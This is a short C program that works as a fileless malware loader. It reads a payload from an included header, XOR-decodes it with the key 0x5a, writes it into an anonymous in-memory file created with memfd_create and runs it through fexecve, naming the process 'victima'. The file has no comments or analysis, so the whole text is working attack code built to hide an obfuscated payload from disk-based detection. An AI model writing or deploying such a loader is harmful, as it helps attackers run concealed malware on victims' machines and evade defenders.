#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <sys/mman.h>
#include <sys/syscall.h>
#include <unistd.h>
#include "payload_larga.h"

int main(void) {
    int fd = syscall(SYS_memfd_create, "carga", 0);
    if (fd < 0) { perror("memfd_create"); return 1; }
    for (unsigned i = 0; i < payload_len; i++) {
        unsigned char b = payload[i] ^ 0x5a;
        if (write(fd, &b, 1) != 1) { perror("write"); return 1; }
    }
    lseek(fd, 0, SEEK_SET);
    char *args[] = { "victima", NULL };
    fexecve(fd, args, environ);
    perror("fexecve");
    return 1;
}
